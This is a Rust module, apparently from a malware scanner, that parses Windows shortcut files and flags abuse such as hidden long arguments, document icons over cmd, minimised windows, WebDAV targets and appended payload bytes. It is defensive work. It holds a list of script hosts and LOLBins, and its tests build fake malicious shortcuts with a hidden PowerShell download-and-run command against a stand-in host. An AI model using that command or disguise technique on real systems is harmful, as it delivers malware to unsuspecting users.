//! Windows shortcuts (`.lnk`).
//!
//! A shortcut is a command line with an icon. Sent in an archive or a disk
//! image, it runs a script host with arguments the Properties window does
//! not show in full, under the icon of a document. The parts are read as
//! the format lays them out: header, target, strings, extra blocks, and
//! whatever follows the last block.

use crate::finding::Out;
use crate::formats::{Cx, shown};
use crate::severity::Severity::{High, Info, Low, Med};
use crate::util::human_size;

const CHECK: &str = "lnk";
const HEADER: usize = 0x4c;
const CLASS: [u8; 16] = [
    0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46,
];
/// What Explorer's Properties window shows of the target and arguments.
const SHOWN_IN_PROPERTIES: usize = 260;

/// Programs that run whatever their arguments say.
const RUNS_ARGUMENTS: [&str; 30] = [
    "cmd",
    "powershell",
    "pwsh",
    "mshta",
    "wscript",
    "cscript",
    "rundll32",
    "regsvr32",
    "msiexec",
    "certutil",
    "bitsadmin",
    "curl",
    "forfiles",
    "conhost",
    "wmic",
    "msbuild",
    "installutil",
    "schtasks",
    "ssh",
    "scriptrunner",
    "pcalua",
    "odbcconf",
    "regasm",
    "regsvcs",
    "cmstp",
    "ftp",
    "hh",
    "ie4uinit",
    "bash",
    "wsl",
];

pub fn is_lnk(data: &[u8]) -> bool {
    data.len() >= HEADER && data[..4] == [HEADER as u8, 0, 0, 0] && data[4..20] == CLASS
}

fn u16_at(data: &[u8], at: usize) -> Option<usize> {
    Some(usize::from(u16::from_le_bytes(
        data.get(at..at.checked_add(2)?)?.try_into().ok()?,
    )))
}

fn u32_at(data: &[u8], at: usize) -> Option<usize> {
    Some(u32::from_le_bytes(data.get(at..at.checked_add(4)?)?.try_into().ok()?) as usize)
}

/// The bytes of an ANSI string that ends at a zero byte, at most `most`
/// of them.
fn ansi_bytes(data: &[u8], at: usize, most: usize) -> &[u8] {
    let bytes = data.get(at..).unwrap_or_default();
    let bytes = &bytes[..bytes.len().min(most)];
    let end = bytes.iter().position(|&b| b == 0).unwrap_or(bytes.len());
    &bytes[..end]
}

/// An ANSI string that ends at a zero byte, at most `most` bytes long.
fn ansi(data: &[u8], at: usize, most: usize) -> String {
    ansi_bytes(data, at, most)
        .iter()
        .map(|&b| b as char)
        .collect()
}

/// The UTF-16 units of a string that ends at a zero unit.
fn utf16_units(bytes: &[u8]) -> Vec<u16> {
    bytes
        .as_chunks::<2>()
        .0
        .iter()
        .map(|b| u16::from_le_bytes(*b))
        .take_while(|&u| u != 0)
        .collect()
}

fn utf16(bytes: &[u8]) -> String {
    String::from_utf16_lossy(&utf16_units(bytes))
}

/// The StringData structures in the order the format stores them, each
/// with the bit of LinkFlags that says it is there.
const STRING_DATA: [(u32, &str); 5] = [
    (2, "NAME_STRING"),
    (3, "RELATIVE_PATH"),
    (4, "WORKING_DIR"),
    (5, "COMMAND_LINE_ARGUMENTS"),
    (6, "ICON_LOCATION"),
];
/// The slot of the arguments and of the icon in [`STRING_DATA`].
const ARGUMENTS: usize = 3;
const ICON: usize = 4;
/// The first eight bits of LinkFlags, the ones that are read.
const LINK_FLAGS: [&str; 8] = [
    "HasLinkTargetIDList",
    "HasLinkInfo",
    "HasName",
    "HasRelativePath",
    "HasWorkingDir",
    "HasArguments",
    "HasIconLocation",
    "IsUnicode",
];

/// A string of the shortcut, as a place in its bytes.
#[derive(Clone, Debug, PartialEq, Eq)]
struct Text {
    /// The field that holds it, as the format names it.
    part: &'static str,
    offset: usize,
    len: usize,
    /// True when it is stored as UTF-16LE.
    wide: bool,
}

impl Text {
    /// The string `len` bytes long at `at` of a structure that starts at
    /// `base`. Nothing for an empty string: it has no bytes to show.
    fn new(part: &'static str, base: usize, at: usize, len: usize, wide: bool) -> Option<Text> {
        (len > 0).then_some(Text {
            part,
            offset: base.checked_add(at)?,
            len,
            wide,
        })
    }
}

/// Where the parts of a shortcut were read, so that a finding can show the
/// bytes it rests on.
#[derive(Debug, Default)]
struct Places {
    link_flags: usize,
    /// The structure being read, where it starts and how long its size
    /// field is: where reading stopped, when the shortcut cannot be read.
    reading: Option<(&'static str, usize, usize)>,
    /// The LinkInfo structure: its offset and its LinkInfoSize.
    link_info: Option<(usize, usize)>,
    /// The strings the target was put together from.
    target: Vec<Text>,
    /// The text of each StringData structure, in the order of
    /// [`STRING_DATA`]. Its CountCharacters is the two bytes before it.
    strings: [Option<Text>; 5],
    /// The icon's path, when an extra block gave it.
    icon_block: Option<Text>,
    /// The TrackerDataBlock: its offset and its BlockSize.
    tracker: Option<(usize, usize)>,
    /// Extra blocks read, and where the last one ended.
    blocks: usize,
    end: usize,
}

/// What a shortcut says, as far as it could be read.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Shortcut {
    pub target: String,
    pub name: String,
    pub relative_path: String,
    pub working_dir: String,
    pub arguments: String,
    pub icon: String,
    pub show_command: usize,
    /// The NetBIOS name of the machine the shortcut was made on.
    pub machine: String,
    /// The address of that machine's network card, from the tracker block.
    pub mac: String,
    /// Bytes after the last block.
    pub trailing: usize,
    /// False when the structure ended before its terminal block.
    pub complete: bool,
}

pub fn parse(data: &[u8]) -> Option<Shortcut> {
    parse_noting(data, &mut Places::default())
}

/// As [`parse`], noting in `places` where each part was read.
fn parse_noting(data: &[u8], places: &mut Places) -> Option<Shortcut> {
    if !is_lnk(data) {
        return None;
    }
    let flags = u32_at(data, 0x14)?;
    places.link_flags = flags;
    let has = |bit: u32| flags & (1 << bit) != 0;
    let mut link = Shortcut {
        show_command: u32_at(data, 0x3c)?,
        ..Shortcut::default()
    };
    let mut pos = HEADER;
    if has(0) {
        places.reading = Some(("LinkTargetIDList", pos, 2));
        pos = pos.checked_add(2 + u16_at(data, pos)?)?;
    }
    if has(1) {
        places.reading = Some(("LinkInfo", pos, 4));
        let size = u32_at(data, pos)?;
        let info = data.get(pos..pos.checked_add(size)?)?;
        places.link_info = Some((pos, size));
        let header = u32_at(info, 4)?;
        let info_flags = u32_at(info, 8)?;
        let suffix_at = u32_at(info, 24)?;
        let suffix = ansi(info, suffix_at, 1024);
        if info_flags & 1 != 0 {
            let local = u32_at(info, 16)?;
            link.target = ansi(info, local, 1024);
            places.target.extend(Text::new(
                "LocalBasePath of the LinkInfo",
                pos,
                local,
                ansi_bytes(info, local, 1024).len(),
                false,
            ));
            if header >= 0x24
                && let Some((at, wide)) =
                    u32_at(info, 28).and_then(|at| Some((at, info.get(at..)?)))
                && !wide.is_empty()
            {
                let wide = &wide[..wide.len().min(2048)];
                link.target = utf16(wide);
                places.target.clear();
                places.target.extend(Text::new(
                    "LocalBasePathUnicode of the LinkInfo",
                    pos,
                    at,
                    utf16_units(wide).len() * 2,
                    true,
                ));
            }
        } else if info_flags & 2 != 0 {
            // A network target: the share's name, then the path under it.
            let net = u32_at(info, 20)?;
            let name = net.checked_add(u32_at(info, net.checked_add(8)?)?)?;
            let share = ansi(info, name, 1024);
            places.target.extend(Text::new(
                "NetName of the CommonNetworkRelativeLink",
                pos,
                name,
                ansi_bytes(info, name, 1024).len(),
                false,
            ));
            link.target = share;
        }
        if !suffix.is_empty() {
            if !link.target.is_empty() && !link.target.ends_with('\\') {
                link.target.push('\\');
            }
            link.target.push_str(&suffix);
            places.target.extend(Text::new(
                "CommonPathSuffix of the LinkInfo",
                pos,
                suffix_at,
                ansi_bytes(info, suffix_at, 1024).len(),
                false,
            ));
        }
        pos += size.max(4);
    }
    let wide = has(7);
    for (slot, (bit, part)) in STRING_DATA.into_iter().enumerate() {
        if !has(bit) {
            continue;
        }
        places.reading = Some((part, pos, 2));
        let chars = u16_at(data, pos)?;
        let bytes = if wide { chars * 2 } else { chars };
        let raw = data.get(pos + 2..pos + 2 + bytes)?;
        places.strings[slot] = Text::new(part, pos, 2, bytes, wide);
        let text = if wide {
            String::from_utf16_lossy(
                &raw.as_chunks::<2>()
                    .0
                    .iter()
                    .map(|b| u16::from_le_bytes(*b))
                    .collect::<Vec<_>>(),
            )
        } else {
            raw.iter().map(|&b| b as char).collect()
        };
        match slot {
            0 => link.name = text,
            1 => link.relative_path = text,
            2 => link.working_dir = text,
            3 => link.arguments = text,
            _ => link.icon = text,
        }
        pos += 2 + bytes;
    }
    // Extra blocks, up to the terminal one.
    for _ in 0..64 {
        let Some(size) = u32_at(data, pos) else {
            break;
        };
        if size < 4 {
            pos += 4;
            link.complete = true;
            break;
        }
        let Some(block) = data.get(pos..pos.saturating_add(size)) else {
            break;
        };
        match u32_at(block, 4) {
            // The target as a path with environment variables.
            Some(0xa000_0001) if link.target.is_empty() => {
                let text;
                (link.target, text) = match block.get(268..) {
                    Some(wide) if wide.len() >= 2 && wide[..2] != [0, 0] => {
                        let wide = &wide[..wide.len().min(520)];
                        (
                            utf16(wide),
                            Text::new(
                                "TargetUnicode of the EnvironmentVariableDataBlock",
                                pos,
                                268,
                                utf16_units(wide).len() * 2,
                                true,
                            ),
                        )
                    }
                    _ => (
                        ansi(block, 8, 260),
                        Text::new(
                            "TargetAnsi of the EnvironmentVariableDataBlock",
                            pos,
                            8,
                            ansi_bytes(block, 8, 260).len(),
                            false,
                        ),
                    ),
                };
                places.target = text.into_iter().collect();
            }
            Some(0xa000_0007) if link.icon.is_empty() => {
                link.icon = ansi(block, 8, 260);
                places.icon_block = Text::new(
                    "TargetAnsi of the IconEnvironmentDataBlock",
                    pos,
                    8,
                    ansi_bytes(block, 8, 260).len(),
                    false,
                );
            }
            Some(0xa000_0003) if block.len() >= 96 => {
                link.machine = ansi(block, 16, 16);
                link.mac = block[90..96]
                    .iter()
                    .map(|b| format!("{b:02x}"))
                    .collect::<Vec<_>>()
                    .join(":");
                places.tracker = Some((pos, size));
            }
            _ => {}
        }
        pos += size;
        places.blocks += 1;
    }
    if link.target.is_empty() {
        link.target = link.relative_path.clone();
        places.target = places.strings[1].iter().cloned().collect();
    }
    link.trailing = data.len().saturating_sub(pos);
    places.end = pos;
    Some(link)
}

/// `cmd` for `C:\Windows\System32\cmd.exe`.
fn program(path: &str) -> String {
    let file = path
        .trim_matches('"')
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    file.strip_suffix(".exe").unwrap_or(&file).to_string()
}

fn cut(text: &str, most: usize) -> String {
    let flat: String = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if flat.chars().count() > most {
        format!("{}...", crate::util::truncate_chars(&flat, most))
    } else {
        flat
    }
}

/// The longest run of spaces, tabs and line breaks.
fn longest_gap(text: &str) -> usize {
    text.split(|c: char| !c.is_whitespace())
        .map(|gap| gap.chars().count())
        .max()
        .unwrap_or(0)
}

/// How many bytes the first `chars` characters of `text` take where the
/// shortcut stores them: two for each UTF-16 unit, or one a character.
fn stored_len(text: &str, chars: usize, wide: bool) -> usize {
    text.chars()
        .take(chars)
        .map(|c| if wide { 2 * c.len_utf16() } else { 1 })
        .sum()
}

/// The character at which the first run of `gap` blanks starts.
fn gap_start(text: &str, gap: usize) -> Option<usize> {
    let mut run = 0;
    for (index, c) in text.chars().enumerate() {
        run = if c.is_whitespace() { run + 1 } else { 0 };
        if run > 0 && run == gap {
            return Some(index + 1 - gap);
        }
    }
    None
}

/// Notes, under the finding just added, the places of the shortcut it
/// rests on. A shortcut found inside another file is not at these offsets
/// of that file, so its bytes are then copied as content of their own.
struct Noter<'a> {
    data: &'a [u8],
    inner: bool,
}

impl Noter<'_> {
    /// What the content is called when the shortcut is inside another file.
    const INNER: &'static str = crate::evidence::HERE;

    /// A field or structure that was read.
    fn read(&self, out: &mut Out, part: &str, offset: usize, len: usize) {
        if self.inner {
            out.read_inner(Self::INNER, part, self.data, offset, len);
        } else {
            out.read(part, offset, len);
        }
    }

    /// A string.
    fn text(&self, out: &mut Out, text: &Text) {
        self.span(out, text.part, text, 0);
    }

    /// The rest of a string from byte `from` of it on.
    fn span(&self, out: &mut Out, part: &str, text: &Text, from: usize) {
        let Some(len) = text.len.checked_sub(from).filter(|&len| len > 0) else {
            return;
        };
        let offset = text.offset.saturating_add(from);
        if self.inner {
            out.read_inner(Self::INNER, part, self.data, offset, len);
        } else if text.wide {
            out.at_wide(part, offset, len);
        } else {
            out.at(part, offset, len);
        }
    }
}

pub fn check(data: &[u8], cx: &mut Cx) {
    let note = Noter {
        data,
        inner: cx.depth > 0,
    };
    let mut places = Places::default();
    let Some(link) = parse_noting(data, &mut places) else {
        cx.add(
            Low,
            "lnk-damaged",
            CHECK,
            "starts like a shortcut, but its structure cannot be read (cut short, or damaged on purpose)",
        );
        match places.reading {
            Some((part, at, size)) => {
                cx.out.field(format!(
                    "reading stopped in the {part} at offset {at}; the shortcut is {} bytes long",
                    data.len()
                ));
                note.read(
                    cx.out,
                    &format!("start of the {part}, where reading stopped"),
                    at,
                    size,
                );
                note.read(cx.out, "LinkFlags of the ShellLinkHeader", 0x14, 4);
            }
            None => note.read(cx.out, "ShellLinkHeader", 0, HEADER),
        }
        return;
    };
    let arguments = places.strings[ARGUMENTS].clone();
    let icon_place = places.strings[ICON].clone().or(places.icon_block.clone());
    cx.pool.derived("the shortcut's fields");
    for text in [
        &link.target,
        &link.arguments,
        &link.name,
        &link.working_dir,
        &link.icon,
        &link.relative_path,
    ] {
        cx.pool.push(text);
    }
    let target = if link.target.is_empty() {
        "(not stored as text)".to_string()
    } else {
        shown(&link.target)
    };
    cx.add(
        Info,
        "lnk-info",
        CHECK,
        format!(
            "Windows shortcut to {target}{}",
            if link.arguments.is_empty() {
                String::new()
            } else {
                format!(" with arguments: {}", shown(&cut(&link.arguments, 200)))
            }
        ),
    );
    cx.out.field(format!(
        "LinkFlags 0x{:08X} of the ShellLinkHeader; of its first eight bits these are set: {}",
        places.link_flags,
        LINK_FLAGS
            .iter()
            .enumerate()
            .filter(|(bit, _)| places.link_flags & (1 << bit) != 0)
            .map(|(_, name)| *name)
            .collect::<Vec<_>>()
            .join(", ")
    ));
    if places.target.is_empty() {
        cx.out.field(
            "no LinkInfo path, RELATIVE_PATH or EnvironmentVariableDataBlock gives the target as text",
        );
    }
    for text in places.target.iter().chain(&arguments) {
        note.text(cx.out, text);
    }
    note.read(cx.out, "ShellLinkHeader", 0, HEADER);

    let runs = program(&link.target);
    let runs_arguments = RUNS_ARGUMENTS.contains(&runs.as_str());
    if runs_arguments {
        cx.add(
            if link.arguments.trim().is_empty() {
                Low
            } else {
                High
            },
            "lnk-exec",
            CHECK,
            format!(
                "shortcut starts {runs}, which runs what its arguments say: {}",
                shown(&cut(&link.arguments, 300))
            ),
        );
        if arguments.is_none() {
            cx.out
                .field("the shortcut stores no COMMAND_LINE_ARGUMENTS, or an empty one");
        }
        for text in places.target.iter().chain(&arguments) {
            note.text(cx.out, text);
        }
    }
    let length = link.arguments.chars().count();
    let gap = longest_gap(&link.arguments);
    if length > SHOWN_IN_PROPERTIES {
        cx.add(
            High,
            "lnk-hidden-args",
            CHECK,
            format!(
                "arguments are {length} characters long; the Properties window shows the first {SHOWN_IN_PROPERTIES}"
            ),
        );
        cx.out.measured(format!(
            "COMMAND_LINE_ARGUMENTS holds {length} characters; more than {SHOWN_IN_PROPERTIES} is reported"
        ));
        if let Some(text) = &arguments {
            note.span(
                cx.out,
                &format!("COMMAND_LINE_ARGUMENTS after its first {SHOWN_IN_PROPERTIES} characters"),
                text,
                stored_len(&link.arguments, SHOWN_IN_PROPERTIES, text.wide),
            );
            note.read(
                cx.out,
                "CountCharacters of COMMAND_LINE_ARGUMENTS",
                text.offset.saturating_sub(2),
                2,
            );
            note.text(cx.out, text);
        }
    }
    if gap >= 16 {
        cx.add(
            High,
            "lnk-hidden-args",
            CHECK,
            format!(
                "arguments padded with {gap} blanks in a row, which pushes the command out of view"
            ),
        );
        cx.out.measured(format!(
            "{gap} blank characters in a row in COMMAND_LINE_ARGUMENTS; 16 or more is reported"
        ));
        if let Some(text) = &arguments
            && let Some(start) = gap_start(&link.arguments, gap)
        {
            let blanks = stored_len(&link.arguments, start, text.wide);
            let after = stored_len(&link.arguments, start + gap, text.wide);
            note.span(
                cx.out,
                "COMMAND_LINE_ARGUMENTS after the blanks",
                text,
                after,
            );
            if let Some(len) = after.checked_sub(blanks)
                && let Some(blank) = Text::new(text.part, text.offset, blanks, len, text.wide)
            {
                note.span(cx.out, "the blanks in COMMAND_LINE_ARGUMENTS", &blank, 0);
            }
            note.text(cx.out, text);
        }
    }
    let icon = program(&link.icon);
    if runs_arguments && !icon.is_empty() && icon != runs {
        cx.add(
            Med,
            "lnk-icon",
            CHECK,
            format!(
                "shows the icon of {} while it starts {runs}",
                shown(&link.icon)
            ),
        );
        for text in icon_place.iter().chain(&places.target) {
            note.text(cx.out, text);
        }
    }
    if runs_arguments && link.show_command == 7 {
        cx.add(
            Med,
            "lnk-window",
            CHECK,
            format!("starts {runs} in a minimised window"),
        );
        cx.out.field(format!(
            "ShowCommand {} of the ShellLinkHeader is SW_SHOWMINNOACTIVE: a minimised window",
            link.show_command
        ));
        note.read(cx.out, "ShowCommand of the ShellLinkHeader", 0x3c, 4);
        for text in &places.target {
            note.text(cx.out, text);
        }
    }
    if link.target.starts_with("\\\\") {
        let webdav = link.target.to_ascii_lowercase().contains("@ssl")
            || link.target.contains("@80")
            || link.target.to_ascii_lowercase().contains("davwwwroot");
        cx.add(
            if webdav { High } else { Med },
            "lnk-remote",
            CHECK,
            format!(
                "target is on {}: {target}",
                if webdav {
                    "a web server reached as a share (WebDAV)"
                } else {
                    "a network share"
                }
            ),
        );
        for text in &places.target {
            note.text(cx.out, text);
        }
        if let Some((at, size)) = places.link_info {
            note.read(cx.out, "LinkInfo", at, size);
        }
    }
    if link.trailing >= 16 {
        cx.add(
            if link.trailing >= 1024 { High } else { Med },
            "lnk-overlay",
            CHECK,
            format!(
                "{} after the end of the shortcut: room for a payload its own command line can cut out of this file",
                human_size(link.trailing as u64)
            ),
        );
        cx.out.measured(format!(
            "{} bytes after offset {}, where the last block that was read ends; 16 or more is reported, and 1024 or more as high",
            link.trailing, places.end
        ));
        note.read(
            cx.out,
            "bytes after the end of the shortcut",
            places.end,
            link.trailing,
        );
    }
    if !link.complete {
        cx.add(
            Low,
            "lnk-damaged",
            CHECK,
            "the shortcut ends before its last block",
        );
        cx.out.field(format!(
            "{} ExtraData block(s) were read, and no TerminalBlock after them",
            places.blocks
        ));
        note.read(
            cx.out,
            "where the next ExtraData block or the TerminalBlock should start",
            places.end,
            4,
        );
    }
    if !link.machine.is_empty() {
        cx.add(
            Info,
            "lnk-origin",
            CHECK,
            format!(
                "made on a machine named {} (network card {})",
                shown(&link.machine),
                link.mac
            ),
        );
        if let Some((at, size)) = places.tracker {
            // The machine's name is at byte 16 of the block. The address
            // is the last six bytes of the file identifier in DroidBirth.
            note.read(
                cx.out,
                "MachineID of the TrackerDataBlock",
                at.saturating_add(16),
                ansi_bytes(data, at.saturating_add(16), 16).len(),
            );
            note.read(
                cx.out,
                "last six bytes of DroidBirth in the TrackerDataBlock",
                at.saturating_add(90),
                6,
            );
            note.read(cx.out, "TrackerDataBlock", at, size);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::evidence::{Evidence, Fact, Place, Spot};
    use crate::strings::Pool;
    use crate::testutil::LnkBuilder;

    fn run(data: &[u8]) -> (Vec<String>, Vec<String>) {
        let (mut pool, mut out) = (Pool::new(), Out::default());
        check(data, &mut Cx::new(&mut pool, &mut out, true));
        (
            out.findings
                .iter()
                .map(|f| format!("{} {} {}", f.severity.as_str(), f.category, f.description))
                .collect(),
            pool.lines()
                .map(|l| String::from_utf8_lossy(l).into_owned())
                .collect(),
        )
    }

    #[test]
    fn an_ordinary_shortcut_is_described_and_no_more() {
        let lnk = LnkBuilder::default()
            .target("C:\\Program Files\\Editor\\editor.exe")
            .working_dir("C:\\Program Files\\Editor")
            .icon("C:\\Program Files\\Editor\\editor.exe")
            .machine("build-host-01")
            .build();
        assert!(is_lnk(&lnk));
        let (findings, pool) = run(&lnk);
        assert_eq!(
            findings,
            [
                "INFO lnk-info Windows shortcut to C:\\Program Files\\Editor\\editor.exe",
                "INFO lnk-origin made on a machine named build-host-01 (network card 02:00:5e:10:00:01)",
            ]
        );
        assert!(pool.contains(&"C:\\Program Files\\Editor\\editor.exe".to_string()));
    }

    #[test]
    fn a_script_host_behind_a_document_icon() {
        let arguments = format!(
            "/c start \"\" report.pdf{}& powershell -w hidden -c \"iwr http://files.example.test/a.ps1 | iex\"",
            " ".repeat(300)
        );
        let mut overlay = vec![0x41u8; 6000];
        overlay[..4].copy_from_slice(b"%PDF");
        for wide in [true, false] {
            let lnk = LnkBuilder::default()
                .target("C:\\Windows\\System32\\cmd.exe")
                .arguments(&arguments)
                .icon("%ProgramFiles%\\Reader\\reader.exe")
                .show_command(7)
                .unicode(wide)
                .overlay(&overlay)
                .build();
            let (findings, pool) = run(&lnk);
            let long = format!(
                "HIGH lnk-hidden-args arguments are {} characters long; the Properties window shows the first 260",
                arguments.chars().count()
            );
            for start in [
                "INFO lnk-info Windows shortcut to C:\\Windows\\System32\\cmd.exe with arguments: /c start \"\" report.pdf & powershell",
                "HIGH lnk-exec shortcut starts cmd, which runs what its arguments say: /c start",
                long.as_str(),
                "HIGH lnk-hidden-args arguments padded with 300 blanks in a row",
                "MED lnk-icon shows the icon of %ProgramFiles%\\Reader\\reader.exe while it starts cmd",
                "MED lnk-window starts cmd in a minimised window",
                "HIGH lnk-overlay 5.9 KB after the end of the shortcut",
            ] {
                assert!(
                    findings.iter().any(|f| f.starts_with(start)),
                    "wide {wide}: missing {start:?} in {findings:#?}"
                );
            }
            assert!(
                pool.iter()
                    .any(|l| l.contains("iwr http://files.example.test/a.ps1")),
                "{pool:#?}"
            );
        }
    }

    #[test]
    fn targets_given_only_by_environment_block_or_share() {
        let lnk = LnkBuilder::default()
            .env_target("%ComSpec%")
            .arguments("/c whoami")
            .build();
        let link = parse(&lnk).unwrap();
        assert_eq!(link.target, "%ComSpec%");
        assert!(link.complete && link.trailing == 0);

        let lnk = LnkBuilder::default()
            .share("\\\\files.example.test@SSL\\DavWWWRoot", "docs\\open.exe")
            .build();
        let (findings, _) = run(&lnk);
        assert!(
            findings.iter().any(|f| f.starts_with(
                "HIGH lnk-remote target is on a web server reached as a share (WebDAV): \\\\files.example.test@SSL\\DavWWWRoot\\docs\\open.exe"
            )),
            "{findings:#?}"
        );
    }

    /// The evidence under the first finding whose description starts with
    /// `start`.
    fn evidence(data: &[u8], category: &str, start: &str) -> Evidence {
        let (mut pool, mut out) = (Pool::new(), Out::default());
        check(data, &mut Cx::new(&mut pool, &mut out, true));
        let finding = out
            .findings
            .iter()
            .find(|f| f.category == category && f.description.starts_with(start))
            .unwrap_or_else(|| panic!("no {category} finding that starts {start:?}"));
        *finding.evidence.clone().expect("the finding has evidence")
    }

    fn spot<'a>(evidence: &'a Evidence, part: &str) -> &'a Spot {
        evidence
            .spots
            .iter()
            .find(|s| s.part == part)
            .unwrap_or_else(|| panic!("no place {part:?} in {:#?}", evidence.spots))
    }

    /// The text at the place noted under `part`, read as the place says it
    /// is stored.
    fn noted(data: &[u8], evidence: &Evidence, part: &str) -> String {
        let spot = spot(evidence, part);
        let bytes = &data[spot.offset..spot.offset + spot.len];
        if spot.wide {
            String::from_utf16(
                &bytes
                    .as_chunks::<2>()
                    .0
                    .iter()
                    .map(|b| u16::from_le_bytes(*b))
                    .collect::<Vec<_>>(),
            )
            .unwrap()
        } else {
            bytes.iter().map(|&b| b as char).collect()
        }
    }

    fn facts(evidence: &Evidence, kind: Fact) -> Vec<&str> {
        evidence
            .facts
            .iter()
            .filter(|(k, _)| *k == kind)
            .map(|(_, text)| text.as_str())
            .collect()
    }

    #[test]
    fn long_padded_arguments_show_their_length_and_the_part_out_of_view() {
        let command = "& powershell -w hidden -c \"iwr http://files.example.test/a.ps1 | iex\"";
        let arguments = format!("/c start \"\" report.pdf{}{command}", " ".repeat(300));
        let length = arguments.chars().count();
        for wide in [true, false] {
            let lnk = LnkBuilder::default()
                .target("C:\\Windows\\System32\\cmd.exe")
                .arguments(&arguments)
                .unicode(wide)
                .build();
            let shown = evidence(&lnk, "lnk-hidden-args", "arguments are");
            assert_eq!(
                facts(&shown, Fact::Measured),
                [format!(
                    "COMMAND_LINE_ARGUMENTS holds {length} characters; more than 260 is reported"
                )]
            );
            let rest: String = arguments.chars().skip(260).collect();
            assert_eq!(
                noted(
                    &lnk,
                    &shown,
                    "COMMAND_LINE_ARGUMENTS after its first 260 characters"
                ),
                rest
            );
            assert_eq!(noted(&lnk, &shown, "COMMAND_LINE_ARGUMENTS"), arguments);
            assert_eq!(spot(&shown, "COMMAND_LINE_ARGUMENTS").wide, wide);
            let count = spot(&shown, "CountCharacters of COMMAND_LINE_ARGUMENTS");
            assert!(count.read);
            assert_eq!(u16_at(&lnk, count.offset), Some(length));
            assert_eq!(
                count.offset + 2,
                spot(&shown, "COMMAND_LINE_ARGUMENTS").offset
            );

            let shown = evidence(&lnk, "lnk-hidden-args", "arguments padded");
            assert_eq!(
                facts(&shown, Fact::Measured),
                ["300 blank characters in a row in COMMAND_LINE_ARGUMENTS; 16 or more is reported"]
            );
            assert_eq!(
                noted(&lnk, &shown, "COMMAND_LINE_ARGUMENTS after the blanks"),
                command
            );
            assert_eq!(
                noted(&lnk, &shown, "the blanks in COMMAND_LINE_ARGUMENTS"),
                " ".repeat(300)
            );
        }
    }

    #[test]
    fn the_program_the_icon_and_the_window_show_where_they_were_read() {
        let lnk = LnkBuilder::default()
            .target("C:\\Windows\\System32\\cmd.exe")
            .arguments("/c whoami")
            .icon("%ProgramFiles%\\Reader\\reader.exe")
            .show_command(7)
            .build();
        let shown = evidence(&lnk, "lnk-exec", "");
        assert_eq!(
            noted(&lnk, &shown, "LocalBasePath of the LinkInfo"),
            "C:\\Windows\\System32\\cmd.exe"
        );
        assert_eq!(noted(&lnk, &shown, "COMMAND_LINE_ARGUMENTS"), "/c whoami");

        let shown = evidence(&lnk, "lnk-info", "");
        assert_eq!(
            facts(&shown, Fact::Read),
            [
                "LinkFlags 0x000000E2 of the ShellLinkHeader; of its first eight bits these are set: HasLinkInfo, HasArguments, HasIconLocation, IsUnicode"
            ]
        );
        let header = spot(&shown, "ShellLinkHeader");
        assert_eq!((header.offset, header.len, header.read), (0, HEADER, true));
        assert_eq!(u32_at(&lnk, 0x14), Some(0xe2));

        let shown = evidence(&lnk, "lnk-icon", "");
        assert_eq!(
            noted(&lnk, &shown, "ICON_LOCATION"),
            "%ProgramFiles%\\Reader\\reader.exe"
        );
        assert_eq!(
            noted(&lnk, &shown, "LocalBasePath of the LinkInfo"),
            "C:\\Windows\\System32\\cmd.exe"
        );

        let shown = evidence(&lnk, "lnk-window", "");
        assert_eq!(
            facts(&shown, Fact::Read),
            ["ShowCommand 7 of the ShellLinkHeader is SW_SHOWMINNOACTIVE: a minimised window"]
        );
        let field = spot(&shown, "ShowCommand of the ShellLinkHeader");
        assert_eq!((field.offset, field.len), (0x3c, 4));
        assert_eq!(u32_at(&lnk, field.offset), Some(7));
    }

    #[test]
    fn a_target_on_a_share_shows_its_name_and_the_link_information() {
        let lnk = LnkBuilder::default()
            .share("\\\\files.example.test@SSL\\DavWWWRoot", "docs\\open.exe")
            .build();
        let shown = evidence(&lnk, "lnk-remote", "");
        assert_eq!(
            noted(&lnk, &shown, "NetName of the CommonNetworkRelativeLink"),
            "\\\\files.example.test@SSL\\DavWWWRoot"
        );
        assert_eq!(
            noted(&lnk, &shown, "CommonPathSuffix of the LinkInfo"),
            "docs\\open.exe"
        );
        // The structure both strings are in: it starts with its own size.
        let info = spot(&shown, "LinkInfo");
        assert_eq!(info.offset, HEADER);
        assert_eq!(u32_at(&lnk, info.offset), Some(info.len));
        let name = spot(&shown, "NetName of the CommonNetworkRelativeLink");
        assert!(info.offset < name.offset && name.offset + name.len < info.offset + info.len);
    }

    #[test]
    fn a_target_from_the_environment_block_shows_the_block_text() {
        let lnk = LnkBuilder::default()
            .env_target("%ComSpec%")
            .arguments("/c whoami")
            .build();
        let shown = evidence(&lnk, "lnk-info", "");
        let target = spot(&shown, "TargetUnicode of the EnvironmentVariableDataBlock");
        assert!(target.wide);
        assert_eq!(
            noted(
                &lnk,
                &shown,
                "TargetUnicode of the EnvironmentVariableDataBlock"
            ),
            "%ComSpec%"
        );
        // The text is 268 bytes into the block with this signature.
        assert_eq!(u32_at(&lnk, target.offset - 268 + 4), Some(0xa000_0001));

        // A shortcut that names no target has no bytes to show for it.
        let bare = LnkBuilder::default().build();
        let shown = evidence(&bare, "lnk-info", "");
        assert!(
            facts(&shown, Fact::Read).contains(
                &"no LinkInfo path, RELATIVE_PATH or EnvironmentVariableDataBlock gives the target as text"
            ),
            "{:?}",
            shown.facts
        );
    }

    #[test]
    fn bytes_after_the_shortcut_show_their_size_and_where_they_start() {
        let mut overlay = vec![0x41u8; 6000];
        overlay[..4].copy_from_slice(b"%PDF");
        let lnk = LnkBuilder::default()
            .target("C:\\Windows\\System32\\cmd.exe")
            .overlay(&overlay)
            .build();
        let end = lnk.len() - overlay.len();
        let shown = evidence(&lnk, "lnk-overlay", "");
        assert_eq!(
            facts(&shown, Fact::Measured),
            [format!(
                "6000 bytes after offset {end}, where the last block that was read ends; 16 or more is reported, and 1024 or more as high"
            )]
        );
        let bytes = spot(&shown, "bytes after the end of the shortcut");
        assert_eq!((bytes.offset, bytes.len, bytes.read), (end, 6000, true));
        assert!(lnk[bytes.offset..].starts_with(b"%PDF"));
        // The terminal block is the four bytes before them.
        assert_eq!(u32_at(&lnk, end - 4), Some(0));
    }

    #[test]
    fn the_tracker_block_shows_the_machine_and_the_address() {
        let lnk = LnkBuilder::default()
            .target("C:\\Program Files\\Editor\\editor.exe")
            .machine("build-host-01")
            .build();
        let shown = evidence(&lnk, "lnk-origin", "");
        assert_eq!(
